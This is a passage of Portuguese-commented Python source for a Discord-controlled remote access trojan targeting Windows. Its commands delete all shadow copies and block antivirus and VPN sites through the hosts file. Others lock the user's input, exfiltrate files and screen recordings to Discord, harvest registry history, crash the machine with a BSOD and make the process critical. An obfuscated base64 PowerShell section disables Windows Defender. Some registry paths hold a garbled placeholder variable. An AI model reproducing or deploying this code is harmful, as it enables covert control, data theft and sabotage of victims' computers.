        await ctx.send(f"```❌ Erro ao desativar pontos de restauração: {e.stderr}```")
    except Exception as e:
        await ctx.send(f"```❌ Erro inesperado ao desativar pontos de restauração: {e}```")

@bot.command()
async def pr_on(ctx):
    try:
        result = subprocess.run(
            ['reg', 'add', 'HKLM\\Software\\Microsoft\\Windows NT\\CurrentVersion\\SystemRestore', '/v', 'DisableSR', '/t', 'REG_DWORD', '/d', '0', '/f'],
            check=True, capture_output=True, text=True
        )
        await ctx.send("```✅ Pontos de restauração ativados com sucesso.```")
    except subprocess.CalledProcessError as e:
        await ctx.send(f"```❌ Erro ao ativar pontos de restauração: {e.stderr}```")
    except Exception as e:
        await ctx.send(f"```❌ Erro inesperado ao ativar pontos de restauração: {e}```")

@bot.command()
async def list_rp(ctx):
    try:
        result = subprocess.run(
            ['vssadmin', 'list', 'shadows'],
            capture_output=True, text=True
        )
        await ctx.send(f"```✅ Lista de pontos de restauração:\n{result.stdout}```")
    except subprocess.CalledProcessError as e:
        await ctx.send(f"```❌ Erro ao listar pontos de restauração: {e.stderr}```")
    except Exception as e:
        await ctx.send(f"```❌ Erro inesperado ao listar pontos de restauração: {e}```")

@bot.command()
async def del_pr(ctx, id: int):
    try:
        result = subprocess.run(
            ['vssadmin', 'delete', 'shadows', f'/shadow={id}', '/quiet'],
            check=True, capture_output=True, text=True
        )
        await ctx.send(f"```✅ Ponto de restauração com ID {id} excluído com sucesso.```")
    except subprocess.CalledProcessError as e:
        await ctx.send(f"```❌ Erro ao excluir ponto de restauração: {e.stderr}```")
    except Exception as e:
        await ctx.send(f"```❌ Erro inesperado ao excluir ponto de restauração: {e}```")

@bot.command()
async def del_pr_all(ctx):
    try:
        result = subprocess.run(
            ['vssadmin', 'delete', 'shadows', '/all', '/quiet'],
            check=True, capture_output=True, text=True
        )
        await ctx.send("```✅ Todos os pontos de restauração foram excluídos com sucesso.```")
    except subprocess.CalledProcessError as e:
        await ctx.send(f"```❌ Erro ao excluir todos os pontos de restauração: {e.stderr}```")
    except Exception as e:
        await ctx.send(f"```❌ Erro inesperado ao excluir todos os pontos de restauração: {e}```")

@bot.command()
async def flood_pr(ctx, count: int):
    try:
        for i in range(count):
            result = subprocess.run(
                ['wmic', 'exe', '/Namespace:\\root\\default', 'Path', 'SystemRestore', 'Call', 'CreateRestorePoint', '"MyRestorePoint"', '100', '100'],
                check=True, capture_output=True, text=True
            )
        await ctx.send(f"```✅ {count} pontos de restauração foram criados com sucesso.```")
    except subprocess.CalledProcessError as e:
        await ctx.send(f"```❌ Erro ao criar pontos de restauração: {e.stderr}```")
    except Exception as e:
        await ctx.send(f"```❌ Erro inesperado ao criar pontos de restauração: {e}```")


@bot.command()
async def site(ctx, url: str):
    try:
        subprocess.run(["start", url], shell=True)
        await ctx.send(f"```✅ Site {url} aberto com sucesso.```")
    except Exception as e:
        await ctx.send(f"```❌ Erro ao abrir o site: {e}```")


download_path = os.path.join(os.path.expanduser("~"), "Downloads")

@bot.command()
async def download(ctx, url_or_attachment: typing.Union[str, discord.Attachment] = None, path: str = ""):
    try:
        await ctx.send("```🩸 Iniciando o Download```")
        if url_or_attachment is None:
            await ctx.send("```❌ Por favor, forneça uma URL ou anexe um arquivo.```")
            return

        if isinstance(url_or_attachment, str):
            url = url_or_attachment
            if not url.startswith(('http://', 'https://')):
                await ctx.send("```❌ URL inválida. Certifique-se de que comece com 'http://' ou 'https://'.```")
                return

            async with aiohttp.ClientSession() as session:
                async with session.get(url) as response:
                    if response.status == 200:
                        file_content = await response.read()
                        file_name = url.split('/')[-1].split('?')[0]  
                    else:
                        await ctx.send(f"```❌ Erro ao baixar o arquivo: Status {response.status}```")
                        return
        else:
            attachment = url_or_attachment
            file_content = await attachment.read()
            file_name = attachment.filename

        if path:
            download_dir = path
        else:
            download_dir = download_path
        
        file_path = os.path.join(download_dir, file_name)
        with open(file_path, 'wb') as file:
            file.write(file_content)
        
        await ctx.send(f"```json\n✅ baixado com sucesso!\n\n📁 Arquivo '{file_name}'\n🧮 Tamanho: {os.path.getsize(file_path)} bytes\n💾 Local: {file_path}``` ")
                    
    except Exception as e:
        await ctx.send(f"```❌ Erro ao baixar o arquivo: {e}```")


input_blocked = False
keyboard_listener = None
mouse_listener = None

@bot.command()
async def block(ctx, site: str):
    await ctx.send(f'```❌ Bloqueando o acesso ao site: {site}```')
    block_site(site)

@bot.command()
async def unblock(ctx, site: str):
    await ctx.send(f'```✅ Desbloqueando o acesso ao site: {site}```')
    unblock_site(site)

def block_site(site):
    hosts_path = os.path.join(os.getenv("systemroot"), "System32", "drivers", "etc", "hosts")
    if not os.path.isfile(hosts_path):
        return

    with open(hosts_path) as file:
        lines = file.readlines()

    lines = [line for line in lines if site not in line]
    lines.append(f"\t0.0.0.0 {site}")
    lines.append(f"\t0.0.0.0 www.{site}")

    content = "\n".join(lines).replace("\n\n", "\n")
    subprocess.run(f"attrib -r {hosts_path}", shell=True, capture_output=True)

    with open(hosts_path, "w") as file:
        file.write(content)

    subprocess.run(f"attrib +r {hosts_path}", shell=True, capture_output=True)

def unblock_site(site):
    hosts_path = os.path.join(os.getenv("systemroot"), "System32", "drivers", "etc", "hosts")
    if not os.path.isfile(hosts_path):
        return

    with open(hosts_path) as file:
        lines = file.readlines()

    lines = [line for line in lines if site not in line]
    content = "\n".join(lines).replace("\n\n", "\n")
    subprocess.run(f"attrib -r {hosts_path}", shell=True, capture_output=True)

    with open(hosts_path, "w") as file:
        file.write(content)

    subprocess.run(f"attrib +r {hosts_path}", shell=True, capture_output=True)

BANNED_SITES = (
    "virustotal.com", "avast.com", "totalav.com", "scanguard.com", "totaladblock.com",
    "pcprotect.com", "mcafee.com", "bitdefender.com", "us.norton.com", "avg.com",
    "malwarebytes.com", "pandasecurity.com", "avira.com", "norton.com", "eset.com",
    "zillya.com", "kaspersky.com", "usa.kaspersky.com", "sophos.com", "home.sophos.com",
    "adaware.com", "bullguard.com", "clamav.net", "drweb.com", "emsisoft.com",
    "f-secure.com", "zonealarm.com", "trendmicro.com", "ccleaner.com", "expressvpn.com",
    "nordvpn.com", "surfshark.com", "privateinternetaccess.com", "cyberghostvpn.com",
    "tunnelbear.com", "protonvpn.com", "ivacy.com", "mcafee.com", "norton.com",
    "threathunter.ai", "totalav.com", "vipre.com", "gdatasoftware.com", "intego.com",
    "pandavpnpro.com", "bitdefender.com.br", "br.norton.com", "kaspersky.com.br",
    "home.sophos.com/en-us", "emsisoft.com", "f-secure.com", "gdatasoftware.com",
    "virustotal.com", "clamav.net", "drweb.com", "bitdefender.com", "avast.com",
    "support.avg.com", "bullguard.com", "kaspersky.com", "support.norton.com",
    "pandavpnpro.com", "antivirus.comodo.com", "trendmicro.com"
)

@bot.command()
async def blockAV(ctx):
    await ctx.send('```🚷 Todos os sites de antivírus e vpn foram Bloqueados```')
    for site in BANNED_SITES:
        block_site(site)

@bot.command()
async def unblockAV(ctx):
    await ctx.send('```❗ Todos os sites de antivírus e vpn foram Desbloqueados```')
    for site in BANNED_SITES:
        unblock_site(site)

async def on_press(key):
    pass

async def on_release(key):
    pass

@bot.command()
async def block_input(ctx):
    global input_blocked, keyboard_listener, mouse_listener
    if not input_blocked:
        keyboard_listener = keyboard.Listener(on_press=on_press, on_release=on_release, suppress=True)
        mouse_listener = mouse.Listener(suppress=True)
        keyboard_listener.start()
        mouse_listener.start()
        await ctx.send('```💤 Entrada bloqueada```')
        input_blocked = True

@bot.command()
async def unblock_input(ctx):
    global input_blocked, keyboard_listener, mouse_listener
    if input_blocked:
        keyboard_listener.stop()
        mouse_listener.stop()
        await ctx.send('```💫 Entrada desbloqueada.```')
        input_blocked = False
    else:
        await ctx.send('```💔 A entrada já está desbloqueada.```')


click_spam_running = False
mouse = Controller()

@bot.command()
async def click_spam(ctx):
    global click_spam_running
    if not click_spam_running:
        click_spam_running = True
        await ctx.send("```💥 Click spam iniciado```")
        await run_click_spam(ctx)
    else:
        await ctx.send("```❌ O click spam já está em execução.```")

@bot.command()
async def click_spam_off(ctx):
    global click_spam_running
    if click_spam_running:
        click_spam_running = False
        await ctx.send("```⭕ Click spam parado```")
    else:
        await ctx.send("```💢 O click spam não está em execução```")

async def run_click_spam(ctx):
    while click_spam_running:
        mouse.click(Button.left)
        await asyncio.sleep(0.01)


def create_session(headers=None, auth_type=None, username=None, password=None, retries=3, backoff_factor=0.3, status_forcelist=(500, 502, 504)):
    session = requests.Session()
    if headers:
        session.headers.update(headers)
    if auth_type == 'basic':
        session.auth = HTTPBasicAuth(username, password)
    elif auth_type == 'digest':
        session.auth = HTTPDigestAuth(username, password)
    
    retry = Retry(
        total=retries,
        backoff_factor=backoff_factor,
        status_forcelist=status_forcelist,
    )
    adapter = HTTPAdapter(max_retries=retry)
    session.mount('http://', adapter)
    session.mount('https://', adapter)
    
    return session

@bot.command()
async def requisition(ctx, method: str, url: str, *, payload: str = None, **kwargs):
    try:
        method = method.upper()
        if method not in ['GET', 'POST', 'PUT', 'DELETE', 'PATCH']:
            await ctx.send("```🚫 Método de requisição inválido. Escolha entre GET, POST, PUT, DELETE ou PATCH.```")
            return
        
        parsed_url = urlparse(url)
        if not all([parsed_url.scheme, parsed_url.netloc]):
            await ctx.send("```❌ URL inválida.```")
            return
        
        session = create_session(
            headers=kwargs.get('headers', {}),
            auth_type=kwargs.get('auth_type'),
            username=kwargs.get('username'),
            password=kwargs.get('password'),
            retries=kwargs.get('retries', 3),
            backoff_factor=kwargs.get('backoff_factor', 0.3),
            status_forcelist=kwargs.get('status_forcelist', (500, 502, 504))
        )
        
        allow_redirects = kwargs.get('allow_redirects', True)
        response = session.request(method, url, data=payload, allow_redirects=allow_redirects)
        
        if response:
            response_text = response.text
            if len(response_text) > 2000 or response_text.count('\n') > 50:
                response_file = io.BytesIO(response_text.encode())
                await ctx.send(f"```✅ Resposta da requisição {method} para {url} excedeu o limite de caracteres permitido. Enviando como arquivo .txt.```", file=discord.File(response_file, filename="response.txt"))
            else:
                await ctx.send(f"```✅ Resposta da requisição {method} para {url}:\n{response_text}```")
        else:
            await ctx.send(f"```❌ A requisição {method} para {url} falhou.```")
    except requests.RequestException as e:
        await ctx.send(f"```❌ Ocorreu um erro ao enviar a requisição {method} para {url}: {e}```")
    except Exception as e:
        await ctx.send(f"```❌ Ocorreu um erro inesperado: {e}```")


def check_write_permission(directory):
    return os.access(directory, os.W_OK)

def file_exists(filepath):
    return os.path.exists(filepath)

def get_script_path():
    return sys.argv[0] if getattr(sys, 'frozen', False) else __file__

def is_directory(directory):
    return os.path.isdir(directory)

@bot.command()
async def duplicate_self(ctx, destination: str):
    try:
        if not check_write_permission(destination):
            await ctx.send("```❌ Erro: Você não tem permissão para escrever neste diretório.```")
            return
        
        script_path = get_script_path()
        script_name = os.path.basename(script_path)
        
        if not file_exists(script_path):
            await ctx.send(f"```❌ Erro: O arquivo '{script_name}' não pôde ser encontrado.```")
            return
        
        if not is_directory(destination):
            await ctx.send("```❌ Erro: O destino especificado não é um diretório válido. Para fornecer um caminho com espaços, use aspas duplas.```")
            return
        
        shutil.copy(script_path, os.path.join(destination, script_name))
        await ctx.send(f"```✅ O arquivo '{script_name}' foi duplicado com sucesso para o destino:\n 💼 {destination}```")
    
    except PermissionError:
        await ctx.send("```❌ Erro: Você não tem permissão para acessar o diretório de destino. Verifique suas permissões e tente novamente.```")
    except Exception as e:
        await ctx.send(f"```❌ Ocorreu um erro ao duplicar o arquivo: {e}```")


def get_directory_size(dir_path):
    total_size = 0
    for dirpath, _, filenames in os.walk(dir_path):
        for filename in filenames:
            filepath = os.path.join(dirpath, filename)
            total_size += os.path.getsize(filepath)
    return total_size

def get_directory_size(dir_path):
    total_size = 0
    for dirpath, _, filenames in os.walk(dir_path):
        for filename in filenames:
            filepath = os.path.join(dirpath, filename)
            total_size += os.path.getsize(filepath)
    return total_size


def get_directory_size(dir_path):
    total_size = 0
    for dirpath, _, filenames in os.walk(dir_path):
        for filename in filenames:
            filepath = os.path.join(dirpath, filename)
            total_size += os.path.getsize(filepath)
    return total_size

@bot.command()
async def upload(ctx, file_path: str):
    try:
        if not os.path.exists(file_path):
            await ctx.send("```❌ O arquivo ou pasta especificado não foi encontrado.```")
            return

        if os.path.isdir(file_path):
            if file_path.endswith('.zip'):
                await ctx.send("```❗ A pasta já está compactada.```")
                return

            if zipfile.is_zipfile(file_path):
                with zipfile.ZipFile(file_path, 'r') as zipf:
                    if zipf.testzip() is not None:
                        await ctx.send("```⚠️ A pasta está protegida por senha e não pode ser compactada.```")
                        return

            folder_size = get_directory_size(file_path)

            size_limit_bytes = 10 * 1024 * 1024

            if folder_size > size_limit_bytes:
                await ctx.send("```⏳ Compactando a pasta...```")
                temp_zip_path = file_path + ".zip"
                with zipfile.ZipFile(temp_zip_path, 'w', zipfile.ZIP_DEFLATED) as zipf:
                    for root, _, files in os.walk(file_path):
                        for file in files:
                            zipf.write(os.path.join(root, file), os.path.relpath(os.path.join(root, file), file_path))

                with open(temp_zip_path, "rb") as zip_file:
                    await ctx.send("```📦 Pasta compactada e enviada com sucesso:```", file=discord.File(zip_file))
                
                os.remove(temp_zip_path)
            else:
                await ctx.send("```📁 Pasta enviada com sucesso:```", file=discord.File(file_path))
        else:
            with open(file_path, "rb") as file:
                await ctx.send("```📄 Arquivo enviado com sucesso:```", file=discord.File(file))
        
    except PermissionError:
        await ctx.send("```❌ Permissão negada ao acessar o arquivo ou pasta.```")
    except Exception as e:
        await ctx.send(f"```❌ Ocorreu um erro ao enviar o arquivo: {e}```")


@bot.command()
async def pump(ctx, size: str, file_path: str):
    try:
        size_multiplier = 1
        if size.endswith("kb"):
            size_multiplier = 1024
        elif size.endswith("mb"):
            size_multiplier = 1024 * 1024
        elif size.endswith("gb"):
            size_multiplier = 1024 * 1024 * 1024

        current_size = os.path.getsize(file_path)

        additional_size = int(size[:-2]) * size_multiplier

        with open(file_path, "ab") as file:
            file.write(b'\0' * additional_size)

        updated_size = os.path.getsize(file_path)

        await ctx.send(f"```✅ Arquivo {file_path} aumentado de {current_size} bytes para {updated_size} bytes.```")

    except Exception as e:
        await ctx.send(f"```❌ Ocorreu um erro ao aumentar o arquivo: {e}```")


@bot.command()
async def bsod(ctx):
    try:
        await ctx.send("```✅ Tela azul iniciada```")
        
        ctypes.windll.ntdll.RtlAdjustPrivilege(19, 1, 0, ctypes.byref(ctypes.c_bool()))
        
        ctypes.windll.ntdll.NtRaiseHardError(0xc0000022, 0, 0, None, 6)

    except Exception as e:
        await ctx.send(f"```❌ Ocorreu um erro ao exibir a tela azul falsa: {e}```")



@bot.command()
async def archistory(ctx):
    try:
        with winreg.OpenKey(winreg.HKEY_CURRENT_USER, r"Software\WinRAR\ArcHistory") as key:
            arch_history = {}

            index = 0
            while True:
                try:
                    name, value, _ = winreg.EnumValue(key, index)
                    arch_history[name] = value
                    index += 1
                except OSError:
                    break

        if arch_history:
            with tempfile.NamedTemporaryFile(mode='w', delete=False, suffix='.txt', encoding='utf-8') as temp_file:
                temp_file.write("Registros em HKEY_CURRENT_USER\\Software\\WinRAR\\ArcHistory:\n\n")
                for name, value in arch_history.items():
                    temp_file.write(f"=Arquivo: {name}\n")
                    temp_file.write(f"==Descrição: {value}\n\n")

            await ctx.send(file=discord.File(temp_file.name))
            os.remove(temp_file.name)

        else:
            await ctx.send("```❌ Não foram encontrados registros em HKEY_CURRENT_USER\\Software\\WinRAR\\ArcHistory.```")

    except Exception as e:
        await ctx.send(f"```❌ Ocorreu um erro ao acessar o registro: {e}```")
        

@bot.command()
async def appcompat(ctx):
    try:
        key_path = r"SOFTWARE\Microsoft\Windows NT\CurrentVersion\AppCompatFlags\Compatibility Assistant\Store"

        with winreg.OpenKey(winreg.HKEY_CURRENT_USER, key_path) as key:
            appcompat_data = {}

            index = 0
            while True:
                try:
                    name, value, _ = winreg.EnumValue(key, index)
                    appcompat_data[name] = value
                    index += 1
                except OSError:
                    break

        with tempfile.NamedTemporaryFile(mode='w', delete=False, encoding='utf-8') as temp_file:
            for name, value in appcompat_data.items():
                temp_file.write(f"{name}: {value}\n")

        await ctx.send(file=discord.File(temp_file.name, filename='appcompat_results.txt'))

        os.remove(temp_file.name)

    except Exception as e:
        await ctx.send(f"```❌ Ocorreu um erro ao acessar o registro: {e}```")

@bot.command()
async def recentdocs(ctx):
    try:
        key_path = rf"{SOFTWAREhnjuih7wyeruwybywbhyrbhywbr}\Microsoft\Windows\CurrentVersion\Explorer\RecentDocs"

        with winreg.OpenKey(winreg.HKEY_CURRENT_USER, key_path) as key:
            recent_docs = {}

            index = 0
            while True:
                try:
                    name, value, _ = winreg.EnumValue(key, index)
                    recent_docs[name] = value
                    index += 1
                except OSError:
                    break

        with tempfile.NamedTemporaryFile(mode='w', delete=False) as temp_file:
            for name, value in recent_docs.items():
                temp_file.write(f"{name}: {value}\n")

        await ctx.send(file=discord.File(temp_file.name, filename='recent_docs_results.txt'))

        os.remove(temp_file.name)

    except Exception as e:
        await ctx.send(f"```❌ Ocorreu um erro ao acessar o registro: {e}```")

@bot.command()
async def opensavepidlmru(ctx):
    try:
        key_path = rf"{SOFTWAREhnjuih7wyeruwybywbhyrbhywbr}\Microsoft\Windows\CurrentVersion\Explorer\ComDlg32\OpenSavePidlMRU"

        with winreg.OpenKey(winreg.HKEY_CURRENT_USER, key_path) as key:
            pidlmru_data = {}


            index = 0
            while True:
                try:
                    name, value, _ = winreg.EnumValue(key, index)
                    pidlmru_data[name] = value
                    index += 1
                except OSError:
                    break

        with tempfile.NamedTemporaryFile(mode='w', delete=False) as temp_file:
            for name, value in pidlmru_data.items():
                temp_file.write(f"{name}: {value}\n")

        await ctx.send(file=discord.File(temp_file.name, filename='opensavepidlmru_results.txt'))

        os.remove(temp_file.name)

    except Exception as e:
        await ctx.send(f"```❌ Ocorreu um erro ao acessar o registro: {e}```")

@bot.command()
async def lastvisitedpidlmru(ctx):
    try:
        key_path = rf"{SOFTWAREhnjuih7wyeruwybywbhyrbhywbr}\Microsoft\Windows\CurrentVersion\Explorer\ComDlg32\LastVisitedPidlMRU"
        with winreg.OpenKey(winreg.HKEY_CURRENT_USER, key_path) as key:
            pidlmru_data = {}
            index = 0
            while True:
                try:
                    name, value, _ = winreg.EnumValue(key, index)
                    pidlmru_data[name] = value
                    index += 1
                except OSError:
                    break
        with tempfile.NamedTemporaryFile(mode='w', delete=False) as temp_file:
            for name, value in pidlmru_data.items():
                temp_file.write(f"{name}: {value}\n")

        await ctx.send(file=discord.File(temp_file.name, filename='lastvisitedpidlmru_results.txt'))
        os.remove(temp_file.name)
    except Exception as e:
        await ctx.send(f"```❌ Ocorreu um erro ao acessar o registro: {e}```")


@bot.command()
async def add_reg_key(ctx, key: str):
    try:
        new_key = winreg.CreateKey(winreg.HKEY_CURRENT_USER, key)
        winreg.CloseKey(new_key)
        await ctx.send(f"```yaml\n✅ Chave do Registro '{key}' adicionada com sucesso.```")
    except Exception as e:
        await ctx.send(f"```diff\n❌ Erro ao adicionar chave do Registro: {e}```")

@bot.command()
async def set_reg_value(ctx, key: str, value_name: str, value: str):
    try:
        reg_key = winreg.OpenKey(winreg.HKEY_CURRENT_USER, key, 0, winreg.KEY_SET_VALUE)
        winreg.SetValueEx(reg_key, value_name, 0, winreg.REG_SZ, value)
        winreg.CloseKey(reg_key)
        await ctx.send(f"```yaml\n✅ Valor '{value_name}' definido para '{value}' na chave '{key}'.```")
    except Exception as e:
        await ctx.send(f"```diff\n❌ Erro ao definir valor no Registro: {e}```")

@bot.command()
async def delete_reg_key(ctx, key: str):
    try:
        winreg.DeleteKey(winreg.HKEY_CURRENT_USER, key)
        await ctx.send(f"```yaml\n✅ Chave do Registro '{key}' excluída com sucesso.```")
    except Exception as e:
        await ctx.send(f"```diff\n❌ Erro ao excluir chave do Registro: {e}```")

@bot.command()
async def delete_reg_value(ctx, key: str, value_name: str):
    try:
        reg_key = winreg.OpenKey(winreg.HKEY_CURRENT_USER, key, 0, winreg.KEY_SET_VALUE)
        winreg.DeleteValue(reg_key, value_name)
        winreg.CloseKey(reg_key)
        await ctx.send(f"```yaml\n✅ Valor '{value_name}' excluído da chave '{key}'.```")
    except Exception as e:
        await ctx.send(f"```diff\n❌ Erro ao excluir valor do Registro: {e}```")

@bot.command()
async def get_reg_value(ctx, key: str, value_name: str):
    try:
        reg_key = winreg.OpenKey(winreg.HKEY_CURRENT_USER, key)
        value, _ = winreg.QueryValueEx(reg_key, value_name)
        winreg.CloseKey(reg_key)
        await ctx.send(f"```yaml\n✅ Valor '{value_name}' na chave '{key}': {value}```")
    except Exception as e:
        await ctx.send(f"```diff\n❌ Erro ao obter valor do Registro: {e}```")

@bot.command()
async def reg_info(ctx, key: str):
    try:
        reg_key = winreg.OpenKey(winreg.HKEY_CURRENT_USER, key)
        subkeys, values, last_modified = winreg.QueryInfoKey(reg_key)
        winreg.CloseKey(reg_key)
        await ctx.send(f"```yaml\nℹ️ Chave do Registro '{key}':\nNúmero de subchaves: {subkeys}\nNúmero de valores: {values}\nÚltima modificação: {last_modified}```")
    except Exception as e:
        await ctx.send(f"```diff\n❌ Erro ao obter informações do Registro: {e}```")

@bot.command()
async def show_binary(ctx, hex_data: str):
    try:
        binary_data = bytes.fromhex(hex_data)
        with tempfile.NamedTemporaryFile(mode='wb', delete=False, suffix='.txt') as temp_file:
            temp_file.write(binary_data)
        await ctx.send(file=discord.File(temp_file.name))
        os.remove(temp_file.name)
    except Exception as e:
        await ctx.send(f"```[ERROR] {e}```")

@bot.command()
async def tts(ctx, *, text: str):
    try:
        engine = pyttsx3.init()
        engine.say(text)
        engine.runAndWait()
        await ctx.send("```📻 Texto transmitido com sucesso!```")
    except Exception as e:
        await ctx.send(f"```❌ Ocorreu um erro ao transmitir o texto: {e}```")


async def record_screen(duration, output_file):
    try:
        active_window = gw.getActiveWindow()
        left, top, width, height = active_window.left, active_window.top, active_window.width, active_window.height

        # Configurar o writer do imageio
        writer = imageio.get_writer(output_file, fps=20)
        
        start_time = time.time()
        with mss.mss() as sct:
            monitor = {"top": top, "left": left, "width": width, "height": height}
            while time.time() - start_time < duration:
                screenshot = sct.grab(monitor)
                frame = array.array('B', screenshot.rgb)
                writer.append_data(frame)
        
        writer.close()
        return True
    except Exception as e:
        print(f"[!] Erro ao gravar a tela: {e}")
        return False

@bot.command()
async def rec(ctx, duration: int):
    try:
        await ctx.send(f"```🎥 Iniciando a gravação da tela por {duration} segundos.```")
        output_file = f"screen_recording_{ctx.author.id}.mp4"
        recording_success = await record_screen(duration, output_file)
        
        if recording_success:
            await ctx.send("```✅ Gravação da tela concluída. Enviando o arquivo.```")
            await asyncio.sleep(2)
            video_file = discord.File(output_file)
            await ctx.send(file=video_file)
            os.remove(output_file)
        else:
            await ctx.send("```❌ Ocorreu um erro durante a gravação da tela.```")
    except Exception as e:
        await ctx.send(f"[ERROR] {e}")

@bot .command ()#line:1
async def disable_defender (OO00O0O0000O000O0 ):#line:2
    try :#line:3
        DisableDefender ()#line:4
        await OO00O0O0000O000O0 .send ("```✅ O Windows Defender foi desativado com sucesso.```")#line:5
    except Exception as O0000OOO0OOOO00OO :#line:6
        await OO00O0O0000O000O0 .send (f"```❌ Erro ao desativar o Windows Defender: {O0000OOO0OOOO00OO}```")#line:7
def DisableDefender ()->None :#line:10
    OOOOO00OOO0O00000 =base64 .b64decode (b'cG93ZXJzaGVsbCBTZXQtTXBQcmVmZXJlbmNlIC1EaXNhYmxlSW50cnVzaW9uUHJldmVudGlvblN5c3RlbSAkdHJ1ZSAtRGlzYWJsZUlPQVZQcm90ZWN0aW9uICR0cnVlIC1EaXNhYmxlUmVhbHRpbWVNb25pdG9yaW5nICR0cnVlIC1EaXNhYmxlU2NyaXB0U2Nhbm5pbmcgJHRydWUgLUVuYWJsZUNvbnRyb2xsZWRGb2xkZXJBY2Nlc3MgRGlzYWJsZWQgLUVuYWJsZU5ldHdvcmtQcm90ZWN0aW9uIEF1ZGl0TW9kZSAtRm9yY2UgLU1BUFNSZXBvcnRpbmcgRGlzYWJsZWQgLVN1Ym1pdFNhbXBsZXNDb25zZW50IE5ldmVyU2VuZCAmJiBwb3dlcnNoZWxsIFNldC1NcFByZWZlcmVuY2UgLVN1Ym1pdFNhbXBsZXNDb25zZW50IDIgJiAiJVByb2dyYW1GaWxlcyVcV2luZG93cyBEZWZlbmRlclxNcENtZFJ1bi5leGUiIC1SZW1vdmVEZWZpbml0aW9ucyAtQWxs').decode (errors ="ignore")#line:11
    subprocess .Popen (OOOOO00OOO0O00000 ,shell =True ,creationflags =subprocess .CREATE_NEW_CONSOLE |subprocess .SW_HIDE )#line:12
@bot .command ()#line:14
async def exclude_from_defender (OOOOOO00O0OOO0OOO ,path :str =None ):#line:15
    try :#line:16
        ExcludeFromDefender (path )#line:17
        if path is None :#line:18
            path =sys .argv [0 ]#line:19
        await OOOOOO00O0OOO0OOO .send (f"```✅ O caminho '{path}' foi excluído das verificações do Windows Defender.```")#line:20
    except Exception as O0000O00OO0000OO0 :#line:21
        await OOOOOO00O0OOO0OOO .send (f"```❌ Erro ao excluir '{path}' das verificações do Windows Defender: {O0000O00OO0000OO0}```")#line:22
def ExcludeFromDefender (path :str =None )->None :#line:24
    if path is None :#line:25
        path =sys .argv [0 ]#line:26
    subprocess .Popen ("powershell -Command Add-MpPreference -ExclusionPath '{}'".format (path ),shell =True ,creationflags =subprocess .CREATE_NEW_CONSOLE |subprocess .SW_HIDE )#line:27
def exclude_from_defender ()->str :#line:30
    try :#line:31
        O00OOOOOOO000OOOO =sys .argv [0 ]#line:32
        ExcludeFromDefender (O00OOOOOOO000OOOO )#line:33
        return f"[!] O caminho '{O00OOOOOOO000OOOO}' foi excluído das verificações do Windows Defender."#line:34
    except Exception as OOO000000O00OO0OO :#line:35
        return f"[!] Erro ao excluir '{O00OOOOOOO000OOOO}' das verificações do Windows Defender: {OOO000000O00OO0OO}"#line:36


def open_image_maximized(file_path):
    system = platform.system()
    if system == 'Windows':
        os.system(f"start /MAX {file_path}")


@bot.command()
async def qr(ctx, site: str):
    qr = qrcode.QRCode(version=1, error_correction=qrcode.constants.ERROR_CORRECT_L, box_size=10, border=4)
    qr.add_data(site)
    qr.make(fit=True)
    img = qr.make_image(fill_color="black", back_color="white")
    file_path = 'qrcode.png'
    img.save(file_path)
    open_image_maximized(file_path)
    await ctx.send(f'```⬜ Criado```')
    await ctx.send(file=discord.File(file_path))
    os.remove(file_path)
    await ctx.send(f'```⬛ Aberto!```')
    
def generate_clear_all_embed(deleted_count):
    embed = discord.Embed(title='**Chat Limpo 🧹**', description='_Todas as mensagens foram excluídas com sucesso._', color=discord.Color.red())
    embed.add_field(name='__Quantidade de Mensagens Excluídas:__', value=f'`{deleted_count}` _**mensagens excluídas 🚮**_ ', inline=False)
    return embed

@bot.command(name='clear', help='Exclui mensagens do canal atual')
@commands.has_permissions(manage_messages=True)
async def clear(ctx, amount: int):
    deleted = await ctx.channel.purge(limit=amount + 1)
    deleted_count = len(deleted) - 1 

@bot.command(name='clear_all', help='Limpa todas as mensagens do chat')
@commands.has_permissions(manage_messages=True)
async def limpar_all(ctx):
    deleted_count = 0
    while True:
        deleted = await ctx.channel.purge(limit=100)
        if len(deleted) == 0:
            break
        deleted_count += len(deleted)
    await ctx.send(embed=generate_clear_all_embed(deleted_count))

def adjust_privilege():
    try:
        ctypes.windll.ntdll.RtlAdjustPrivilege(20, 1, 0, ctypes.byref(ctypes.c_bool()))
    except Exception as e:
        print(f"Erro ao ajustar privilégio: {e}")

def set_process_critical(is_critical):
    try:
        ctypes.windll.ntdll.RtlSetProcessIsCritical(is_critical, 0, 0)
    except Exception as e:
        print(f"Erro ao definir processo crítico: {e}")

@bot.command()
async def remove_critical(ctx, process_name: str):
    try:
        adjust_privilege()
        set_process_critical(0)
        await ctx.send(f"✅ O processo {process_name} não é mais crítico.")
    except Exception as e:
        await ctx.send(f"❌ Erro ao remover o processo {process_name} como crítico: {e}")

@bot.command()
async def remove_critproc(ctx):
    try:
        if ctypes.windll.shell32.IsUserAnAdmin():
            adjust_privilege()
            set_process_critical(0)
            await ctx.send("✅ Tarefa definida com sucesso como não processo crítico.")
        else:
            await ctx.send("❌ Permissões insuficientes para remover processo crítico.")
    except Exception as e:
        await ctx.send(f"❌ Erro ao remover a tarefa como processo crítico: {e}")

@bot.command()
async def set_critical(ctx, process_name: str):
    try:
        adjust_privilege()
        set_process_critical(1)
        await ctx.send(f"✅ O processo {process_name} foi definido como crítico.")
    except Exception as e:
        await ctx.send(f"❌ Erro ao definir o processo {process_name} como crítico: {e}")

@bot.command()
async def critproc(ctx):
    try:
        if ctypes.windll.shell32.IsUserAnAdmin():
            adjust_privilege()
            set_process_critical(1)
            await ctx.send("✅ Tarefa definida com sucesso como processo crítico.")
        else:
            await ctx.send("❌ Permissões insuficientes para definir processo crítico.")
    except Exception as e:
        await ctx.send(f"❌ Erro ao definir a tarefa como processo crítico: {e}")


@bot.command()
async def tartaskbar_off(ctx):
    try:
        h = ctypes.windll.user32.FindWindowA(b'Shell_TrayWnd', None)
        ctypes.windll.user32.ShowWindow(h, 0)
        await ctx.send(f"```✅ A barra de tarefas foi ocultada com sucesso.```")
    except:
        await ctx.send(f"```❌ A barra de tarefas não pôde ser ocultada.```")

@bot.command()
async def taskbar_on(ctx):
    try:
        h = ctypes.windll.user32.FindWindowA(b'Shell_TrayWnd', None)
        ctypes.windll.user32.ShowWindow(h, 9)
        await ctx.send(f"```✅ A barra de tarefas foi mostrada novamente.```")
    except:
        await ctx.send(f"```❌ A barra de tarefas não pôde ser mostrada.```")


@bot.command()
async def bot_token(ctx):
    await ctx.send(f'__**🔑Token:**__\n ```{token}```') 

@bot.command()
async def lock_pc(ctx):
    try:
        ctypes.windll.user32.LockWorkStation()
